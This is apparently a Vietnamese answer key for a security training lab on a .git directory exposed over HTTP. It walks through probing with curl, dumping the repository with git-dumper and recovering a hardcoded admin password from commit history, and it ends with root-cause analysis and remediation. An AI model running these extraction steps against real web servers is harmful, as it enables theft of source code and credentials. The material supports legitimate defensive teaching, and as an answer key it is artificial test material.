# Đáp án & giải thích — Bài tập 2 (.git lộ qua HTTP)

## Đáp án kỹ thuật

1. Dò path lộ:
   ```bash
   curl -s -o /dev/null -w "%{http_code}\n" http://localhost:8080/.git/HEAD
   # => 200  (trong khi .env trả 404)
   ```
2. Tải repo về bằng git-dumper:
   ```bash
   git-dumper http://localhost:8080/.git/ ./dump
   ```
3. Điều tra lịch sử:
   ```bash
   cd dump && git log --oneline --all
   ```
   Kết quả:
   ```
   1eed786 Them README
   0465e27 Them CHANGELOG
   1775b3f Security fix: chuyen credential sang bien moi truong
   990187f Them script deploy nhanh len server demo
   e7e6fa5 Initial commit: AssetTrack portal dang nhap
   ```
   Credential nằm trong commit `e7e6fa5` (và còn trong diff của commit
   `1775b3f` — chính là commit "fix"):
   ```
   ADMIN_USER = "assettrack-admin"
   ADMIN_PASS = "4ssetTr@ck_Deploy#99"
   ```
4. Đăng nhập `http://localhost:8001` với cặp trên → thành công ngay lần đầu.

## Root cause — 2 lớp nguyên nhân

### Lớp 1 — Lỗi mã nguồn (giống bài 1)
Credential hardcode trong `config.py`, sau đó "fix" bằng cách xoá khỏi code
hiện tại nhưng không viết lại lịch sử git → vẫn còn nguyên trong các commit
cũ. Bằng chứng: diff của commit `e7e6fa5` và `1775b3f`.

### Lớp 2 — Lỗi quy trình/hạ tầng vận hành (MỚI so với bài 1)
File `deploy.sh` (được chính commit vào repo, ở commit `990187f`) cho thấy
quy trình deploy dùng:
```bash
rsync -av ./ user@assettrack-prod:/var/www/html/assettrack/
```
Lệnh này copy **nguyên thư mục dự án, bao gồm cả `.git`**, thẳng vào webroot
— đây chính là nguyên nhân khiến `.git` (và do đó toàn bộ lịch sử, kể cả
credential đã "xoá") trở thành file tĩnh công khai truy cập được qua web,
dù bản thân code đang chạy (`config.py` ở HEAD) đã sạch. Đây là một root
cause **độc lập** với lớp 1: dù không có credential nào bị hardcode trong
lịch sử git, việc `.git` lộ vẫn đáng báo động vì để lộ toàn bộ cấu trúc code,
logic nghiệp vụ, comment nội bộ...

## Vì sao `git clone` thường thất bại nhưng `git-dumper` thì được

Git hỗ trợ 2 kiểu giao thức qua HTTP:
- **Smart HTTP**: server chạy service `git-upload-pack`, phản hồi đúng giao
  thức git (negotiiate refs, pack theo yêu cầu) — đây là cách GitHub/GitLab
  hoạt động, và là điều `git clone` mặc định mong đợi.
- **Dumb HTTP**: server chỉ serve file tĩnh (không hiểu gì về git). `git
  clone` vẫn CÓ THỂ dùng chế độ này, nhưng đòi hỏi repo phải có sẵn
  `.git/info/refs` và `.git/objects/info/packs` — các file này chỉ được
  sinh ra khi ai đó chạy `git update-server-info`. Một server bị lộ `.git`
  do **tình cờ** (deploy nhầm) gần như chắc chắn **không có** các file này,
  nên `git clone` báo lỗi kiểu *"dumb http transport does not support..."*
  hoặc *"repository not found"*.

`git-dumper` không phụ thuộc vào `info/refs`/`info/packs`. Nó tự:
1. Lấy `.git/HEAD` → biết branch hiện tại (vd `refs/heads/master`)
2. Lấy `.git/refs/heads/master` (hoặc `packed-refs`) → biết commit hash mới nhất
3. Lấy object của commit đó (`.git/objects/xx/yyyy...`) → giải nén, đọc ra
   con trỏ tới cây thư mục (tree) và commit cha
4. Đệ quy lặp lại cho mọi object được tham chiếu (tree → blob, commit cha →
   commit ông...) cho tới khi lấy đủ toàn bộ lịch sử

Đây thuần tuý là hàng loạt **HTTP GET** tới các path đã biết trước (object
hash), không cần server hiểu giao thức git.

## Tái hiện thủ công (không có git-dumper)

```bash
# 1. Lay HEAD va ref
curl -s http://localhost:8080/.git/HEAD
curl -s http://localhost:8080/.git/refs/heads/master
# 2. Voi moi hash tim duoc, tai object tuong ung (2 ky tu dau = thu muc, con lai = ten file)
curl -s http://localhost:8080/.git/objects/<2-ky-tu-dau>/<phan-con-lai> -o obj
# 3. Giai nen bang zlib (git object duoc nen zlib)
python3 -c "import zlib,sys; print(zlib.decompress(open('obj','rb').read()))"
# 4. Doc duoc noi dung object (commit/tree/blob), lay tiep cac hash no tro toi, lap lai de duyet het
```
Đây chính xác là thuật toán mà `git-dumper` tự động hoá.

## Khuyến nghị khắc phục

1. **Rotate credential** đã lộ (bắt buộc, như bài 1).
2. **Chặn ở tầng web server**: cấu hình Nginx/Apache từ chối truy cập mọi
   path bắt đầu bằng `.` (deny `/\.` ), hoặc tốt hơn — **không bao giờ** đặt
   thư mục `.git` trong webroot.
3. **Sửa quy trình CI/CD/deploy**: build/deploy chỉ copy **artifact đã
   build** (không copy nguyên thư mục source kèm `.git`), hoặc dùng
   `.rsync-filter`/`--exclude=.git` tường minh trong lệnh rsync.
4. **Giám sát chủ động diện rộng**: dùng `gobuster dir -u https://target.com
   -w wordlist-chua-.git-HEAD` hoặc nuclei template `exposures/` (có sẵn
   template `git-config` / `git-head` phát hiện chính xác lỗi này) để quét
   định kỳ toàn bộ domain/subdomain của tổ chức.
5. Thêm bước kiểm thử "DAST nhẹ" ngay sau mỗi lần deploy: tự động `curl` các
   path nhạy cảm (`.git/HEAD`, `.env`, `.svn/entries`, `*.bak`) và fail build
   nếu có path nào trả về 200.
